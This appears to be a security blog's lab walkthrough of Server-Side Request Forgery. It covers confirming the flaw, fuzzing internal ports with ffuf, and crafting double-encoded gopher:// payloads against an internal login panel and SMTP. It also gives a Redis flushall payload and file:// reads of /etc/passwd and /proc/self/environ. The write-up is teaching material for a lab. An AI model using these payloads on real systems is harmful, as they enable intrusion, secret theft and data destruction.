

SSRF (Server-Side Request Forgery) is a vulnerability that allows an attacker to manipulate a web application into sending requests from the server to internal resources that shouldn't be reachable from the outside. Basically, the server does the dirty work for you — you tell it where to go and it goes, without the firewall catching on because the request originates from inside. With this, an attacker can reach internal systems, bypass firewalls, and pull sensitive information that would otherwise be locked down.


In the diagram below we can clearly see both attack flows. On the blue side, a regular user sends a request to the web application and the server processes it normally — a completely legitimate flow. On the red side, the attacker takes advantage of a form in the application to inject a malicious URL, and instead of the server rejecting it, it processes it and starts making requests toward internal servers — databases, cloud services, protected files — everything that would normally be out of reach. The firewall doesn't catch it because the request doesn't come from the outside, it comes from the server itself.

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf.png" style="max-width:100%; border-radius:8px;">


When a web application accepts URLs directly from the user without validating them, the attacker can do more than just point to internal hosts — they can also manipulate the **protocol scheme** to achieve completely different outcomes depending on what the server supports. These are the most commonly used in real exploitation:

**`http://` and `https://`**  
The most basic one. Used to make the server send requests to internal endpoints that aren't reachable from the outside, bypass WAFs, or hit services like the AWS metadata endpoint (`http://169.254.169.254`).

**`file://`**  
Tells the server to read a local file instead of making a network request. This turns a basic SSRF into an LFI. Real examples:

```
file:///etc/passwd
file:///proc/self/environ
```

**`gopher://`**  
The most powerful and least talked about. Lets you send arbitrary bytes to any service — used to make HTTP POST requests, talk to Redis, MySQL, SMTP, memcached, whatever is running internally. Real example against Redis:

```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall
```

### Vulnerability Identify SSRF

We observed that the web application includes a remote document fetcher feature, which accepts a user-supplied URL via the `GET /fetch?url=` parameter. This immediately caught our attention as a potential SSRF entry point, since the server appears to be the one initiating the outbound request rather than the client's browser.

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf2.png" style="max-width:100%; border-radius:8px;">

To confirm this, we spun up a local HTTP server using Python's built-in server or any equivalent  and supplied its address as the value of the `url` parameter:


```bash
python3 -m http.server 9001
```

Upon sending the request, we observed an incoming connection in our server logs originating from the application's backend IP, confirming that the server  not the browser  is performing the request. This validates the SSRF vulnerability.

```
Serving HTTP on 0.0.0.0 port 9001 (http://0.0.0.0:9001/) ...
172.20.0.3 - - [03/Sep/2026 22:36:47] "GET /test.pdf HTTP/1.1" 200 -
```


Intercepting the request with Burp Suite, we sent a request to the internal server at `127.0.0.1` targeting `index.php`. The server responded with the full source code of the file, confirming that this is a **non-blind SSRF** — the application returns the response directly to us, meaning we can read the output of every internal request we make.

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf3.png" style="max-width:100%; border-radius:8px;">


### System Enumeration 

Now that SSRF is confirmed and non-blind, we leverage the vulnerability to enumerate internal ports and gather information about the services running on the target system. By iterating through common ports via the `url` parameter, we can determine which ones are open based on whether the server returns a valid response or a connection error.

To automate this process, we use **ffuf** and generate a port list with `seq`:

```bash
# generamos los puertos
seq 1 10000 > ports.txt

# enumeramos los puertos  
ffuf -ic -c -w ./ports.txt -u "http://172.20.0.3/fetch?url=http://127.0.0.1:FUZZ/"  -fl 46  -mc 200
```

Open ports return a valid HTTP response. Closed ports return a connection error or are filtered by response size  that difference is what allows us to map the internal attack surface without ever touching the network directly.


```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0
________________________________________________

 :: Method           : GET
 :: URL              : http://172.20.0.3/fetch?url=http://127.0.0.1:FUZZ/
 :: Wordlist         : FUZZ: /home/bda/Desktop/lab/ssrf-lab/ports.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200
 :: Filter           : Response lines: 46
________________________________________________

80                      [Status: 200, Size: 5563, Words: 1030, Lines: 92, Duration: 210ms]
3000                    [Status: 200, Size: 3066, Words: 556, Lines: 54, Duration: 105ms]
8080                    [Status: 200, Size: 4321, Words: 644, Lines: 79, Duration: 115ms]
```


Now that we have identified the open ports, we proceed to enumerate each one. Accessing port 3000 through the SSRF vulnerability, the server returns an internal login panel belonging to the PayTrack Internal Payment Panel. The page contains an HTML form that sends a `POST` request to `/internal/login` with a `password` parameter:

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf4.png" style="max-width:100%; border-radius:8px;">

This endpoint is not reachable from the internet  it is only accessible through the SSRF vulnerability. Since the login form requires a `POST` request, we cannot interact with it using


##### **1. Gopher Protocol - Manual Payload Construction**

To interact with the internal login endpoint on port 3000, we cannot use the `http://` scheme since it only supports GET requests. Instead, we use the `gopher://` protocol, which allows us to send arbitrary bytes directly to a TCP socket — including a fully crafted HTTP POST request.

The process requires double URL encoding because the payload travels through two layers: first the `url` parameter of the web application, then the gopher socket itself.

**Step 1 — The original POST request:**

```
POST /internal/login HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

password=admin
```

**Step 2 — First URL encoding** (spaces become `%20`, newlines become `%0D%0A`):

```
POST%20/internal/login%20HTTP/1.1%0D%0AHost:%20127.0.0.1:3000%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2014%0D%0A%0D%0Apassword%3Dadmin
```

We then add the gopher prefix and selector:

```
gopher://127.0.0.1:3000/_POST%20/internal/login%20HTTP/1.1%0D%0AHost:%20127.0.0.1:3000%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2014%0D%0A%0D%0Apassword%3Dadmin
```

**Step 3 — Second URL encoding** (every `%` becomes `%25`, since the `url` parameter itself gets encoded when sent):

```
gopher%3A%2F%2F127.0.0.1%3A3000%2F_POST%2520%2Finternal%2Flogin%2520HTTP%2F1.1%250D%250AHost%3A%2520127.0.0.1%3A3000%250D%250AContent-Type%3A%2520application%2Fx-www-form-urlencoded%250D%250AContent-Length%3A%252014%250D%250A%250D%250Apassword%253Dadmin
```

The double encoding is required to prevent a malformed URL error — if only one encoding is applied, the web application decodes the payload before passing it to the socket, breaking the HTTP structure and causing a `400 Bad Request`.****

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf5.png" style="max-width:100%; border-radius:8px;">


##### **2. Gopherus — Automated Payload Generation**

To avoid the tedious manual URL encoding process, we can use [Gopherus](https://github.com/tarunkant/Gopherus), a tool that automatically generates valid gopher URLs. It requires Python 2 with pip installed.

The tool supports the following services:

```
mysql, postgresql, fastcgi, redis, smtp, zabbix,
pymemcache, rbmemcache, phpmemcache, dmpmemcache
```

Note that Gopherus does not support generic HTTP endpoints — it is designed specifically for backend services and protocols. For HTTP-based internal endpoints like our login panel, the manual method covered previously is required.

To demonstrate Gopherus, we generate a gopher payload targeting an internal SMTP server, simulating an email sent from the target machine:


```bash
python2 gopherus.py --exploit smtp
```

```
python2 gopherus.py --exploit smtp


  ________              .__
 /  _____/  ____ ______ |  |__   ___________ __ __  ______
/   \  ___ /  _ \\____ \|  |  \_/ __ \_  __ \  |  \/  ___/
\    \_\  (  <_> )  |_> >   Y  \  ___/|  | \/  |  /\___ \
 \______  /\____/|   __/|___|  /\___  >__|  |____//____  >
        \/       |__|        \/     \/                 \/

		author: $_SpyD3r_$


Give Details to send mail: 

Mail from :  user_attacker@admin.com
Mail To :  admin@admin.com
Subject :  Hello Admin!
Message :  Hi!

Your gopher link is ready to send Mail: 

gopher://127.0.0.1:25/_MAIL%20FROM:user_attacker%40admin.com%0ARCPT%20To:admin%40admin.com%0ADATA%0AFrom:user_attacker%40admin.com%0ASubject:Hello%20Admin%21%0AMessage:Hi%21%0A.

-----------Made-by-SpyD3r-----------
```

This payload, when supplied to the vulnerable `url` parameter, causes the server to send an email through the internal SMTP service — without any direct access to it from the outside.

### **Local File Inclusion via SSRF**

Since the application accepts user-supplied URLs without validating the scheme, we can abuse the `file://` protocol to read local files directly from the server's filesystem. Instead of pointing to an HTTP endpoint, we supply a local file path:

```
GET /test-webhook?url=file:///etc/passwd HTTP/1.1
Host: 172.22.0.2
```

The server processes the request and returns the contents of `/etc/passwd` directly in the response — confirming that SSRF can be chained into a Local File Inclusion (LFI):

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf6.png" style="max-width:100%; border-radius:8px;">

From here we can read any file the server process has access to:

```
file:///etc/passwd
file:///app/web.py
file:///etc/environment
file:///proc/self/environ
```